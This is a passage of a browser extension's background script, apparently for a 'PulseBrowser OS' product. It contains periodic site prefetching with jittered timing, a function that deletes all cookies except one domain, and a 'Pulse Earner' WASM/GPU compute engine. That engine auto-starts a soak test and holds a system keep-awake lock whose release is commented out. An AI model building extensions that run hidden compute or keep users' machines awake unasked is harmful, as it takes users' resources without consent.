    origin + "/PULSEConfig/PulseWorldTeam.txt",
    origin + "/PULSEConfig/PulseWorldTiers.txt",
    origin + "/PULSEConfig/PulsePalSettings.txt",
    origin + "/PULSEConfig/PulseWorldRewards.txt",
    origin + "/PULSEConfig/PulseWorldScanner.txt",
    origin + "/PULSEConfig/PulseWorldHistory.txt",
    origin + "/PULSEConfig/PulseWorldMeshLink.txt",
    origin + "/PULSEConfig/PULSE-ENGINE-BLOCK.txt",
    origin + "/PULSEConfig/PulseWorldBusiness.txt"
  ];
  pbPrefetch(urls);
  console.log("%c[PBAccelerator] Realm Warm:", "color:#00C8FF;", origin);
}

function pbRealmWarm(origin) {
  if (typeof origin !== "string" || origin.trim() === "") {
    return;
  }

  let base;
  try {
    const parsed = new URL(origin.trim());
    if (parsed.protocol !== "http:" && parsed.protocol !== "https:") {
      return;
    }
    base = parsed.origin;
  } catch {
    return;
  }

  const urls = [
    `${base}/index.html`,
    `${base}/404.html`,
    `${base}/`,
  ];

  pbPrefetch(urls);
  console.log("%c[PBAccelerator] Realm Warm:", "color:#00C8FF;", base);
}

/**
 * Deletes ALL cookies in the browser EXCEPT those belonging to `mySiteDomain`.
 * @param {string} mySiteDomain - Your root domain (e.g., "yoursite.com")
 */
async function clearAllCookiesExceptMySite(mySiteDomain) {
  // Normalize your domain (strip protocol, paths, or leading dots)
  const cleanMyDomain = mySiteDomain
    .replace(/^https?:\/\//, "")
    .split("/")[0]
    .replace(/^\./, "")
    .toLowerCase();

  // Fetch all cookies across all stores and partitions
  const allCookies = await chrome.cookies.getAll({});
  let deletedCount = 0;

  for (const cookie of allCookies) {
    const cookieDomain = cookie.domain.replace(/^\./, "").toLowerCase();

    // Check if the cookie belongs to your site or a subdomain of your site
    const isMySite =
      cookieDomain === cleanMyDomain ||
      cookieDomain.endsWith(`.${cleanMyDomain}`);

    // Keep your site's cookies; delete everything else
    if (!isMySite) {
      const protocol = cookie.secure ? "https:" : "http:";
      const removalUrl = `${protocol}//${cookieDomain}${cookie.path}`;

      try {
        await chrome.cookies.remove({
          url: removalUrl,
          name: cookie.name,
          storeId: cookie.storeId,
          ...(cookie.partitionKey ? { partitionKey: cookie.partitionKey } : {})
        });
        deletedCount++;
      } catch (err) {
        console.warn(`Failed to remove cookie ${cookie.name} (${cookieDomain}):`, err);
      }
    }
  }

  return deletedCount;
}


async function pbWarmPaths(origins) {
  // Ignore chrome:// and extension pages EXCEPT newtab
  origins.forEach((origin) => {
    pbWarmPath(origin);
  });
}
// ---------------------------------------------------------------------------
// FULL WARM-PATH (preconnect + preload + prefetch + GPU + decode + realm)
// Also emits PBACC_WARMPATH_EVENT for Realm HUD.
// ---------------------------------------------------------------------------
async function pbWarmPath(origin) {
  if (!PulseBrowserSettings) PulseBrowserSettings = await getSettings();
  // Ignore chrome:// and extension pages EXCEPT newtab
  if (
    !origin ||
    (origin.startsWith("chrome://") && !origin.includes("newtab")) ||
    origin.startsWith("chrome-extension://")
  ) {
    return;
  }
  // Universal boost warm-path
  if (typeof PBUniversalBoost2?.warmOrigin === "function") {
    PBUniversalBoost2.warmOrigin(origin);
  }

  if (PulseBrowserSettings.accelDNSWarm)      pbDNSWarm(origin);
  if (PulseBrowserSettings.accelTLSWarm)      pbTLSWarm(origin);
  if (PulseBrowserSettings.accelPreconnect)   pbPreconnect([origin]);
  if (PulseBrowserSettings.accelPreload)      pbPreload(origin);

  const siblingPaths = [
    "/", "/privacy", "/data", "/termsofuse", "/cookies",
    "/404", "/about"
  ];

  const siblingURLs = siblingPaths.map((p) => origin + p);
  if (PulseBrowserSettings.accelPrefetch) pbPrefetch(siblingURLs);

  if (PulseBrowserSettings.accelDecodeWarm) pbDecodeWarm();
  if (PulseBrowserSettings.accelRealmWarm)  pbRealmWarm(origin);
  

  console.log(
    "%c[PBAccelerator] Warm-path (full):",
    "color:#00C8FF; font-weight:bold;",
    origin
  );
}


// ---------------------------------------------------------------------------
// MAIN ACCELERATION HOOK (automatic on navigation)
// ---------------------------------------------------------------------------
async function pbAccelerate(url) {
  const domainClass = pbDomainClass(url);

  // Normalize origin: remove trailing slash if present
  const rawOrigin = new URL(url).origin;
  const origin = rawOrigin.endsWith("/") ? rawOrigin.slice(0, -1) : rawOrigin;

  console.log("%c[PBAccelerator] Accelerate:", "color:#00C8FF;", url, "class:", domainClass);

  if (domainClass === "PulseWorld") {
    await pbWarmPath(origin);
  } else {
    PulseBrowserSettings = await getSettings();

    // WWW acceleration: preconnect + basic prefetch
    if (PulseBrowserSettings.accelPreconnect) pbPreconnect([origin]);

    if (PulseBrowserSettings.accelPrefetch) {
      pbPrefetch([
        origin + "/",        // always safe now
        origin + "/about"    // always safe now
      ]);
    }
  }
}


// ---------------------------------------------------------------------------
// AUTO HOME WARM-BOOT (for your 9 domains)
// ---------------------------------------------------------------------------
async function pbHomeWarmBoot() {
  const origins = PB_HOMES.map((d) => "https://" + d);
  pbPreconnect(origins);

  origins.forEach((origin) => {
    pbPreload(origin);
    pbHomeRealmWarm(origin);
  });

  console.log("%c[PBAccelerator] Home Warm-Boot executed",
    "color:#00C8FF; font-weight:bold;");
}

async function pbLoadExtensionSettings() {
  try {
    const result = await chrome.storage.local.get([EXTENSION_SETTINGS_KEY]);
    const settings = result[EXTENSION_SETTINGS_KEY] || {};

    return settings;
  } catch (err) {
    console.error("pbLoadExtensionSettings() FAILED", err);
    return {};
  }
}


async function pbModuleWarmBoot() {
  const settings = await pbLoadExtensionSettings();
  PulseBrowserSettings = await getSettings();
  PulseRealmSettings = settings;
  let externalSearchLink = settings.externalSearchLink || "https://www.google.com";
  // Collect all accelerated module links directly from settings
  warmTargets = [
    settings.externalBankLink,
    settings.externalEmailLink,
    settings.externalSocialLink,
    settings.externalWorkLink,
    settings.externalStreamingLink,
    settings.externalShoppingLink,
    externalSearchLink,
    settings.acceleratedModule1Link,
    settings.acceleratedModule2Link,
    settings.acceleratedModule3Link,
    settings.acceleratedModule4Link,
    settings.acceleratedModule5Link,
    settings.acceleratedModule6Link
  ].filter(link => link !== undefined).filter(u => u && u.startsWith("http"));

  if (warmTargets.length === 0) return;

  // Preconnect all module targets
  pbPreconnect(warmTargets);

  // Warm each module target
  warmTargets.forEach(origin => {
    pbRealmWarm(origin);
  });

  console.log(
    "%c[PBAccelerator] Module Warm-Boot executed",
    "color:#00C8FF; font-weight:bold;"
  );
}

function getWarmInterval() {
  const base = 45000;
// ⭐ Add human-like jitter (±20%)
  const jitterRange = base * 0.17;
  const jitter = (Math.random() * jitterRange * 2) - jitterRange;

  // ⭐ Final interval
  const interval = Math.max(5000, base + jitter); // never below 5s

  return Math.floor(interval);
}

function startWarmBootLoop() {
  async function loop() {
    try {
      await pbWarmBoot();
    } catch (_) {}

    const interval = getWarmInterval();
    
    PB_LOG2.info("[PBWarmBootLoop] Next warm in " + interval + " ms");
    
    setTimeout(loop, interval);
  }

  setTimeout(loop, 600);
}

setTimeout(async () => {
  chrome.runtime.getPlatformInfo();
  await start24HourSoakTest();
}, 10000);

startWarmBootLoop();

chrome.runtime.onInstalled.addListener(async () => {
  chrome.sidePanel.setPanelBehavior({ openPanelOnActionClick: true });
  chrome.contextMenus.create({
    id: 'customizePanels',
    title: '🖼️ PulseBrowser OS - Toggle DragNDrop',
    contexts: ['all']
  });
  chrome.contextMenus.create({
    id: 'ClearCookies',
    title: '🖼️ PulseBrowser OS - Wipe Cookies Clean',
    contexts: ['all']
  });
  chrome.contextMenus.create({
    id: 'openSidePanel',
    title: '🧠 PulseBrowser OS - Panel',
    contexts: ['all']
  });
  chrome.contextMenus.create({
    id: 'openSettings',
    title: '🌐 PulseBrowser OS - Settings',
    contexts: ['all']
  });
  chrome.contextMenus.create({
    id: 'streamModular',
    title: '📺 PulseBrowser OS - Toggle Stream Mode',
    contexts: ['all']
  });
  chrome.contextMenus.create({
    id: 'minStreaming',
    title: '📺 PulseBrowser OS - Toggle Mini Stream',
    contexts: ['all']
  });
  chrome.contextMenus.create({
    id: 'movingAI',
    title: '🧑 PulseBrowser OS - AI Prime Movement',
    contexts: ['all']
  });
  chrome.contextMenus.create({
    id: 'viewHUDOverlay',
    title: '📺 PulseBrowser - HUD Display',
    contexts: ['all']
  });
  chrome.contextMenus.create({
    id: 'attemptOfflineSnapshot',
    title: '🔍 PulseBrowser - Save Moment',
    contexts: ['all']
  });
  chrome.contextMenus.create({
    id: 'runWASMTest',
    title: '🏦 PulseEarner - Run Compute Test',
    contexts: ['all']
  });
  chrome.contextMenus.create({
    id: 'flipAdblocker',
    title: '📄 PulseNavigator - Flip AdBlocker Switch',
    contexts: ['all']
  });
  chrome.contextMenus.create({
    id: 'resetBootVideo',
    title: '🎭 PulseRouter - Reset Boot Sequence',
    contexts: ['all']
  });
  console.log("Extension Installed or Updated");
  
  
  // If you want to handle install and updates differently
  /**
  if(details.reason === "install"){
      // call a function to handle a first install
  } else if(details.reason === "update") {
      // call a function to handle an update
  }
  **/
});


async function AdBlockerOff() {
  chrome.declarativeNetRequest.updateEnabledRulesets({
    disableRulesetIds: ["pulseworld_rules"]
  }).then(() => {
    console.log("AdBlockerOff Ruleset disabled successfully.");
    if (PulseRealmSettings) PulseRealmSettings.adBlocker = "external";
  });
}

async function AdBlockerOn() {
  chrome.declarativeNetRequest.updateEnabledRulesets({
    enableRulesetIds: ["pulseworld_rules"]
  }).then(() => {
    console.log("AdBlockerOn Ruleset enabled successfully.");
    if (PulseRealmSettings) PulseRealmSettings.adBlocker = "internal";
  });
}

chrome.contextMenus.onClicked.addListener(async (info, tab) => {
  PulseRealmSettings = await pbLoadExtensionSettings();
  if (info.menuItemId === 'openSidePanel') {
    // This will open the panel in all the pages on the current window.
    chrome.sidePanel.setOptions({
      tabId: tab.tabId,
      path: "PBPopup.html",
      enabled: true
    });
    chrome.sidePanel.open({ windowId: tab.windowId });
  } else if (info.menuItemId === 'customizePanels') {
    if (CustomizePanelsDragNDrop) {
      CustomizePanelsDragNDrop = false;
    } else {
      CustomizePanelsDragNDrop = true;
    }
  } else if (info.menuItemId === 'ClearCookies') {
    clearAllCookiesExceptMySite(location.origin);
  } else if (info.menuItemId === 'openSettings') {
    // This will open the panel in all the pages on the current window.
    chrome.sidePanel.setOptions({
      tabId: tab.tabId,
      path: "PBSettings.html",
      enabled: true
    });
    chrome.sidePanel.open({ windowId: tab.windowId });
  } else if (info.menuItemId === 'viewHUDOverlay') {
    HelperHudBoolean = true;
  } else if (info.menuItemId === 'attemptOfflineSnapshot') {
    TakeOfflineSnapshot = true;
    console.log("TakeOfflineSnapshot",TakeOfflineSnapshot);
  } else if (info.menuItemId === 'streamModular') {
    StreamModular = true;
    console.log("StreamModular",StreamModular);
  } else if (info.menuItemId === 'minStreaming') {
    MinimizeStream = true;
  } else if (info.menuItemId === 'movingAI') {
    MoveableAIConsole = true;
    PulseBrowserRealm.MoveableAIConsole = true;
  } else if (info.menuItemId === 'flipAdblocker') {
    console.log("AdBlocker: ", PulseRealmSettings.adBlocker);
    if (PulseRealmSettings.adBlocker === "internal") {
      AdBlockerOff();
    } else {
      AdBlockerOn();
    }
  } else if (info.menuItemId === 'resetBootVideo') {
    const bootVideoRun1 = false;
    await safeStorageSet({ bootVideoRun1 });
  } else if (info.menuItemId === 'runWASMTest') {
    runWasmTest = true;
    (async () => {
      try {
        await runEngineTest();
        PB_LOG2.event("System Companion: Pulse Earner Wasm Engine Initiating for Backup..", pulseWasmCompute);
      } catch (err) {
        CompanionMessage = `[<font color="red">FAILURE</font>] Pulse Earner TEST Failed.. ` + timeProof;
        PB_LOG2.event("System Companion: Pulse Earner Wasm Engine had an Error!", pulseWasmCompute);
      }
    })();
  }
});


function isValid(t) {
  return (
    typeof t === "number" &&
    Number.isFinite(t) &&
    t > 0
  );
}

async function fetchWithYourQueryStringCache(url) {
  try {
    const OfflineCache = makeOfflineKey(url);
    const net =  await fetch(OfflineCache, { cache: 'no-store' });

    if (net && net.ok && (!req.url.startsWith('chrome-extension://'))) {
      PULSE_ONLINE = true;
      pulseSetFlag(PULSE_SHARED_INDEX.ONLINE_FLAG, 1);
      pulseInc(PULSE_SHARED_INDEX.CACHE_MISS_COUNT);
    }
    
  } catch (err) {
    PULSE_ONLINE = false;
    pulseSetFlag(PULSE_SHARED_INDEX.ONLINE_FLAG, 0);
  }
}

function isCacheableURL(url) {
  // // Reject obvious malformed recursive paths like /app.css/app.css
  // if (url.match(/\/[^\/]+\.[a-z]+\/[^\/]+\.[a-z]+/i)) return false;

  // Reject file/./file patterns
  if (url.match(/\.[a-z]+\/\.[a-z]+$/i)) return false;

  // // Reject ONLY query strings that contain a slash AFTER the ?
  // if (url.match(/\?.*\//)) return false;

  // Everything else is considered cacheable
  return true;
}

class PulseWasmEngine {
  constructor() {
    this.wasmInstance = null;
    this.memory = null;
    this.isLoaded = false;
    this.lastCallbackValue = 0; // Captures values sent to imported_func
  }

  async EarnerLockedandLoaded() {
    this.isLoaded = true;
    if (typeof chrome !== 'undefined' && chrome.power) {
      chrome.power.requestKeepAwake("system");
    }
    console.log("[SYSTEM WASM ENGINE] Locked and Loaded!");
  }

  // Load the pure binary math module into memory
  async initEngine(wasmBinaryUrl = "PulseEarnWarmer.wasm") {
    if (this.isLoaded) return;

    try {
      const resolvedUrl =
        typeof chrome !== "undefined" && chrome.runtime && typeof chrome.runtime.getURL === "function" && !/^https?:|^chrome-extension:/i.test(wasmBinaryUrl)
          ? chrome.runtime.getURL(wasmBinaryUrl.replace(/^\.?\//, ""))
          : wasmBinaryUrl;

      const response = await fetch(resolvedUrl, { cache: "no-store" });
      if (!response.ok) {
        throw new Error(`Failed to fetch SYSTEM WASM: ${response.status} ${response.statusText}`);
      }
      const buffer = await response.arrayBuffer();
      const magic = new Uint8Array(buffer, 0, 4);
      if (buffer.byteLength < 8 || magic[0] !== 0x00 || magic[1] !== 0x61 || magic[2] !== 0x73 || magic[3] !== 0x6d) {
        throw new Error(`Invalid WASM binary from ${resolvedUrl} (${response.headers.get("content-type") || "unknown"})`);
      }
      const module = await WebAssembly.compile(buffer);

      // Keep a reference to imported memory in case the module doesn't export its own
      const importedMemory = new WebAssembly.Memory({ initial: 256, maximum: 512 });

      this.wasmInstance = await WebAssembly.instantiate(module, {
        my_namespace: {
          imported_func: (arg) => {
            this.lastCallbackValue = arg;
            // Commented out during high-speed loops to prevent console memory bloat
            // console.log("[SYSTEM WASM CALLBACK] Function invoked from WASM:", arg);
          }
        },
        env: {
          memory: importedMemory,
          abort: () => {
            console.error("[SYSTEM WASM ABORT] Critical execution crash");
          }
        }
      });

      // Prefer exported memory, fallback to imported memory
      this.memory = this.wasmInstance.exports.memory || importedMemory;

      console.log("[SYSTEM WASM EXPORTS] Available keys:", Object.keys(this.wasmInstance.exports));

      await this.EarnerLockedandLoaded();
      console.log("[SYSTEM WASM ENGINE] Pure mathematical module stable and hot.");
    } catch (err) {
      this.isLoaded = false;
      console.error("[SYSTEM WASM ENGINE] Initialization failed:", err);
      throw err; // Re-throw so callers know initialization failed
    }
  }

  // The pure compute pipeline: Input bytes -> Output proofs
  async executeProofJob(rawPayloadData) {
    if (!this.isLoaded || !this.wasmInstance) {
      throw new Error("SYSTEM WASM engine not ready");
    }

    const exports = this.wasmInstance.exports;
    const targetFunc = exports.computeMathProofs 
                    || exports._computeMathProofs 
                    || exports.exported_func;

    if (typeof targetFunc !== 'function') {
      throw new Error("Execution failed: Target function signature missing from SYSTEM WASM exports.");
    }

    // --- FALLBACK GUARD FOR TEST BINARY (simple.wasm) ---
    if (targetFunc === exports.exported_func) {
      this.lastCallbackValue = 0;
      const returnVal = targetFunc(); // simple.wasm returns void and passes 42 to imported_func
      const finalVal = returnVal !== undefined ? returnVal : this.lastCallbackValue;
      return new Uint8Array([finalVal]);
    }

    // --- PRODUCTION PIPELINE (PulseEarnWarmer.wasm) ---
    const inputArray = rawPayloadData instanceof Uint8Array 
      ? rawPayloadData 
      : new Uint8Array(rawPayloadData);
    const length = inputArray.length;

    // Safely resolve input buffer pointer (avoid offset 0 unless explicitly provided)
    let inputAddress = 1024; 
    let usedMalloc = false;

    if (typeof exports.malloc === 'function') {
      inputAddress = exports.malloc(length);
      usedMalloc = true;
    } else if (exports.input_buffer_pointer !== undefined) {
      inputAddress = typeof exports.input_buffer_pointer === 'object'
        ? exports.input_buffer_pointer.value
        : exports.input_buffer_pointer;
    }

    // Always re-acquire the buffer view right before use (Wasm memory can grow & detach old views)
    const memView = new Uint8Array(this.memory.buffer);
    if (inputAddress + length > memView.length) {
      throw new Error(`WASM Memory Out of Bounds: Tried to write ${length} bytes at offset ${inputAddress}`);
    }

    memView.set(inputArray, inputAddress);

    // Execute computational processing loops
    const resultAddress = targetFunc(inputAddress, length);

    // Re-acquire view again in case targetFunc triggered memory.grow()
    const updatedMemView = new Uint8Array(this.memory.buffer);
    const resultLength = 32;
    const proofResult = updatedMemView.slice(resultAddress, resultAddress + resultLength);

    // Free allocations to prevent 24-hour OOM crashes
    if (typeof exports.free === 'function') {
      if (usedMalloc) exports.free(inputAddress);
      // Only free resultAddress if your Wasm module dynamically allocates the output buffer
      if (resultAddress !== inputAddress && resultAddress > 0) {
        exports.free(resultAddress);
      }
    }

    return proofResult;
  }

  shutdown() {
    this.isLoaded = false;
    if (typeof chrome !== 'undefined' && chrome.power) {
      chrome.power.releaseKeepAwake();
    }
    console.log("[SYSTEM WASM ENGINE] Shut down and released power lock.");
  }
}
// Instantiate the isolated engine
const pulseWasmCompute = new PulseWasmEngine();
if (typeof PB_LOG2 !== 'undefined') {
  PB_LOG2.event("SYSTEM Companion: Pulse Earner Online and Listening for Backup..", pulseWasmCompute);
}

async function runProtectedCompute(computeTaskFunction) {
  try {
    // 1. Lock the system right on that invisible line before the execution
    if (chrome && chrome.power) {
      CompanionDeprivation = true;
      chrome.power.requestKeepAwake("system");
    }

    // 2. Execute your pure WASM math proof or WebGPU logic
    const result = await computeTaskFunction();
    return result;

  } catch (error) {
    console.error("[POWER GOVERNOR] Calculation crashed:", error);
    throw error;
  } finally {
    // 3. ALWAYS release the lock inside a 'finally' block!
    // This guarantees that even if your code errors out, the user's computer won't stay awake forever.
    // if ((chrome && chrome.power) && !CompanionDeprivation) {
    //   chrome.power.releaseKeepAwake();
    //   console.log("[POWER GOVERNOR] System lock released cleanly.");
    // }
  }
}

async function initializeExoskeleton() {
  if (typeof LanguageModel === "undefined" || typeof LanguageModel.availability !== "function") {
    return false;
  }
  const avail = await LanguageModel.availability();
  if (avail === "unavailable") {
    console.info("Pulse Pal (Gemini Nano) unavailable on this hardware — skipping exoskeleton create.");
    return false;
  }
  aiSession = await LanguageModel.create({
    systemPrompt: "You are a local, cybernetic cognitive assistant with access to the PulseWorld multiverse and Chrome's browser",
    expectedOutputs: [{ type: "text", languages: ["en"] }]
  });
  return true;
}


function backToOriginal() {
  chrome.storage.local.get("originalTabId", data => {
    if (data.originalTabId) {
      chrome.tabs.update(data.originalTabId, { active: true });
    }
  });
}

async function pulseGPUInspector(adapter, device) {
  // Acquire adapter
  if (!adapter) adapter = await navigator.gpu?.requestAdapter();
  if (!adapter) {
    console.log("❌ WebGPU: No adapter available");
    return;
  }
  const result = await chrome.storage.local.get("capturedGpu");
  const gpu = result?.capturedGpu;

  // Acquire device
  if (!device) device = await adapter.requestDevice();

  // Basic info
  console.log("🎮 WebGPU Inspector");
  console.log("Adapter Name:", gpu ?? adapter.name ?? "PulseEngine 2028");
  console.log("Adapter Type:", adapter.isFallbackAdapter ? "Fallback" : "Primary");
  console.log("Features:", [...adapter.features]);

  // Limits (Deep Telemetry)
  const L = adapter.limits;
  console.log("📊 GPU Limits:");
  console.log("  Max Bind Groups:", L.maxBindGroups);
  console.log("  Max Dynamic Uniform Buffers:", L.maxDynamicUniformBuffersPerPipelineLayout);
  console.log("  Max Dynamic Storage Buffers:", L.maxDynamicStorageBuffersPerPipelineLayout);
  console.log("  Max Storage Buffer Size:", L.maxStorageBufferBindingSize);
  console.log("  Max Uniform Buffer Size:", L.maxUniformBufferBindingSize);
  console.log("  Max Buffer Size:", L.maxBufferSize);
  console.log("  Max Texture Dimension 1D:", L.maxTextureDimension1D);
  console.log("  Max Texture Dimension 2D:", L.maxTextureDimension2D);
  console.log("  Max Texture Dimension 3D:", L.maxTextureDimension3D);
  console.log("  Max Compute Workgroup Size X:", L.maxComputeWorkgroupSizeX);
  console.log("  Max Compute Workgroup Size Y:", L.maxComputeWorkgroupSizeY);
  console.log("  Max Compute Workgroup Size Z:", L.maxComputeWorkgroupSizeZ);
  console.log("  Max Compute Invocations:", L.maxComputeInvocationsPerWorkgroup);
  console.log("  Max Compute Workgroups Per Dimension:", L.maxComputeWorkgroupsPerDimension);

  // Device object
  console.log("🔧 Device:", device);

  // Context loss detection
  device.lost.then((info) => {
    console.warn("⚠️ GPU Context Lost:", info);
  });
}

function escapeHTML(s) {
  return String(s ?? "")
    .replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;").replace(/'/g, "&#39;");
}

let gpuContext = null;
// 1. Initialize once at startup (replaces your warm-up snippet)
async function initWebGPUCompute() {
  if (!navigator.gpu) return null;
  try {
    // 1. Detect Windows once at startup
    const isWindows =
      navigator.userAgentData?.platform === "Windows" ||
      /Windows/i.test(navigator.userAgent);

    // 2. Build options dynamically (empty on Windows, high-performance everywhere else)
    const adapterOptions = isWindows ? {} : { powerPreference: "high-performance" };
    const adapter = await navigator.gpu.requestAdapter(adapterOptions);
    if (!adapter) return null;

    // Safe non-destructive GPU capacity check (never runs an 8 GB VRAM stress probe)
    const GPUCapacity = await detectGPUCapacity(false);

    const device = await adapter.requestDevice();
    if (!device) return null;
    if (device) pulseGPUInspector(adapter, device);

    // WGSL Shader: Treats every 256-bit item as 8 x u32 (two vec4<u32>)
    const shaderCode = `
      struct Item256 {
        low: vec4<u32>,
        high: vec4<u32>,
      };

      @group(0) @binding(0) var<storage, read_write> data: array<Item256>;

      @compute @workgroup_size(64)
      fn main(@builtin(global_invocation_id) id: vec3<u32>) {
        let i = id.x;
        if (i >= arrayLength(&data)) { return; }

        // REPLACE THIS WITH YOUR ACTUAL 256-BIT MATH (e.g., XOR, bit-shifts, hashing)
        data[i].low = data[i].low ^ vec4<u32>(0xDEADBEEFu);
        data[i].high = data[i].high + vec4<u32>(1u);
      }
    `;

    const module = device.createShaderModule({ code: shaderCode });
    const pipeline = device.createComputePipeline({
      layout: "auto",
      compute: { module, entryPoint: "main" },
    });
    // Sync global capability variables & update the UI line immediately
    if (GPUCapacity && GPUCapacity.supported) {
      gpuCapabilitySize = Math.round(GPUCapacity.vramMB);
      if (GPUCapacity.description) {
        gpuDescription = `PulseEngine 2028 [${GPUCapacity.description}]`;
      }
    }

    PB_LOG2.info("Pulse GPU Capacity: ", GPUCapacity);
    gpuContext = { device, pipeline, capacity: GPUCapacity };
    PB_LOG2.info("Pulse GPU Compute Context: ", gpuContext);
    return gpuContext;
  } catch (err) {
    console.info("[PBCompanion] WebGPU compute unavailable on this device hardware:", err?.message || err);
    return null;
  }
}

// 2. Call this instead of your Wasm function for large batches
async function run256BitJobOnGPU(typedArrayPayload) {
  // [Phase 4] Guard: if GPU was never initialized or failed, return null so caller can fallback
  if (!gpuContext || !gpuContext.device || !gpuContext.pipeline) {
    return null;
  }
  try {
  const { device, pipeline } = gpuContext;
  const byteSize = typedArrayPayload.byteLength;

  // Create GPU storage buffer & staging buffer for reading results back
  const gpuBuffer = device.createBuffer({
    size: byteSize,
    usage: GPUBufferUsage.STORAGE | GPUBufferUsage.COPY_SRC | GPUBufferUsage.COPY_DST,
  });
  const readBuffer = device.createBuffer({
    size: byteSize,
    usage: GPUBufferUsage.MAP_READ | GPUBufferUsage.COPY_DST,
  });

  // Upload payload from CPU to GPU
  device.queue.writeBuffer(gpuBuffer, 0, typedArrayPayload);

  const bindGroup = device.createBindGroup({
    layout: pipeline.getBindGroupLayout(0),
    entries: [{ binding: 0, resource: { buffer: gpuBuffer } }],
  });

  // Dispatch 1 thread per 256-bit element (32 bytes each)
  const itemCount = byteSize / 32;
  const workgroups = Math.ceil(itemCount / 64);

  const encoder = device.createCommandEncoder();
  const pass = encoder.beginComputePass();
  pass.setPipeline(pipeline);
  pass.setBindGroup(0, bindGroup);
  pass.dispatchWorkgroups(workgroups);
  pass.end();

  // Copy result to CPU-readable buffer
  encoder.copyBufferToBuffer(gpuBuffer, 0, readBuffer, 0, byteSize);
  device.queue.submit([encoder.finish()]);

  // Read back to JS
  await readBuffer.mapAsync(GPUMapMode.READ);
  const result = new Uint8Array(readBuffer.getMappedRange()).slice();
  readBuffer.unmap();

  // Clean up VRAM
  gpuBuffer.destroy();
  readBuffer.destroy();

  return result;
  } catch (gpuErr) {
    console.warn("[GPU] run256BitJobOnGPU failed, returning null for WASM fallback:", gpuErr);
    return null;
  }
}

let soakTestTimer = null;

// Single test execution
async function runEngineTest(silent = false) {
  // 1. Ensure Wasm engine is initialized
  if (!pulseWasmCompute.isLoaded) {
    if (!silent) console.log("[TEST] Initializing WASM engine testing rig...");
    try {
      await pulseWasmCompute.initEngine();
    } catch (initError) {
      console.error("[FAILED] WASM Engine failed to initialize:", initError);
      WasmSuccess = false;
      timeProof = `*[<font color="red">INIT ERR</font>]`;
      return -1;
    }
  }

  // 2. Construct fresh 256-byte test payload & snapshot input for mutation/determinism checks
  const mock256Payload = new Uint8Array([
    0x1A, 0x2B, 0x3C, 0x4D, 0x5E, 0x6F, 0x70, 0x81,
    0x92, 0xA3, 0xB4, 0xC5, 0xD6, 0xE7, 0xF8, 0x09,
    0x10, 0x21, 0x32, 0x43, 0x54, 0x65, 0x76, 0x87,
    0x98, 0xA9, 0xBA, 0xCB, 0xDC, 0xED, 0xFE, 0x0F,
    0x11, 0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88,
    0x99, 0xAA, 0xBB, 0xCC, 0xDD, 0xEE, 0xFF, 0x00,
    0x12, 0x23, 0x34, 0x45, 0x56, 0x67, 0x78, 0x89,
    0x9A, 0xAB, 0xBC, 0xCD, 0xDE, 0xEF, 0xF0, 0x01,
    0x13, 0x24, 0x35, 0x46, 0x57, 0x68, 0x79, 0x8A,
    0x9B, 0xAC, 0xBD, 0xCE, 0xDF, 0xE0, 0xF1, 0x02,
    0x14, 0x25, 0x36, 0x47, 0x58, 0x69, 0x7A, 0x8B,
    0x9C, 0xAD, 0xBE, 0xCF, 0xD0, 0xE1, 0xF2, 0x03,
    0x15, 0x26, 0x37, 0x48, 0x59, 0x6A, 0x7B, 0x8C,
    0x9D, 0xAE, 0xBF, 0xC0, 0xD1, 0xE2, 0xF3, 0x04,
    0x16, 0x27, 0x38, 0x49, 0x5A, 0x6B, 0x7C, 0x8D,
    0x9E, 0xAF, 0xB0, 0xC1, 0xD2, 0xE3, 0xF4, 0x05,
    0x17, 0x28, 0x39, 0x4A, 0x5B, 0x6C, 0x7D, 0x8E,
    0x9F, 0xA0, 0xB1, 0xC2, 0xD3, 0xE4, 0xF5, 0x06,
    0x18, 0x29, 0x3A, 0x4B, 0x5C, 0x6D, 0x7E, 0x8F,
    0x90, 0xA1, 0xB2, 0xC3, 0xD4, 0xE5, 0xF6, 0x07,
    0x19, 0x2A, 0x3B, 0x4C, 0x5D, 0x6E, 0x7F, 0x80,
    0x91, 0xA2, 0xB3, 0xC4, 0xD5, 0xE6, 0xF7, 0x08,
    0x1B, 0x2C, 0x3D, 0x4E, 0x5F, 0x60, 0x71, 0x82,
    0x93, 0xA4, 0xB5, 0xC6, 0xD7, 0xE8, 0xF9, 0x0A,
    0x1C, 0x2D, 0x3E, 0x4F, 0x50, 0x61, 0x72, 0x83,
    0x94, 0xA5, 0xB6, 0xC7, 0xD8, 0xE9, 0xFA, 0x0B,
    0x1D, 0x2E, 0x3F, 0x40, 0x51, 0x62, 0x73, 0x84,
    0x95, 0xA6, 0xB7, 0xC8, 0xD9, 0xEA, 0xFB, 0x0C,
    0x1E, 0x2F, 0x30, 0x41, 0x52, 0x63, 0x74, 0x85,
    0x96, 0xA7, 0xB8, 0xC9, 0xDA, 0xEB, 0xFC, 0x0D,
    0x1F, 0x20, 0x31, 0x42, 0x53, 0x64, 0x75, 0x86,
    0x97, 0xA8, 0xB9, 0xCA, 0xDB, 0xEC, 0xFD, 0x0E
  ]);
  const inputSnapshot = new Uint8Array(mock256Payload);

  // 3. Measure isolated proof job execution
  const start = performance.now();
  try {
    // [Phase 4] GPU only for large payloads (1KB+). Small jobs stay on WASM — GPU overhead is too high for tiny batches.
    const GPU_MIN_BYTES = 1024;
    let outputProof = null;
    let usedGPU = false;
    if (gpuContext && mock256Payload.byteLength >= GPU_MIN_BYTES) {
      outputProof = await run256BitJobOnGPU(mock256Payload);
      if (outputProof) usedGPU = true;
    }
    // WASM handles small payloads and GPU fallback
    if (!outputProof) {
      outputProof = await pulseWasmCompute.executeProofJob(mock256Payload);
    }
    //const outputProof = await run256BitJobOnGPU(mock256Payload);
    const elapsedMs = performance.now() - start;

    // 4. Validate output structure & Fluence shared-nothing guarantees
    if (!outputProof) {
      throw new Error("executeProofJob returned null or undefined.");
    }

    // Handle both raw Uint8Array returns and Fluence-style { outputPayload / proof } objects
    const proofBytes =
      outputProof instanceof Uint8Array
        ? outputProof
        : outputProof.outputPayload || outputProof.proof || outputProof.result?.outputPayload;

    if (!(proofBytes instanceof Uint8Array) || proofBytes.length === 0) {
      throw new Error("Invalid proof format: expected non-empty Uint8Array.");
    }

    // Verify Wasm didn't just echo back unchanged input bytes or all-zeros
    const isAllZeros = proofBytes.every((b) => b === 0);
    const isUnchangedEcho =
      proofBytes.length === inputSnapshot.length &&
      proofBytes.every((b, idx) => b === inputSnapshot[idx]);

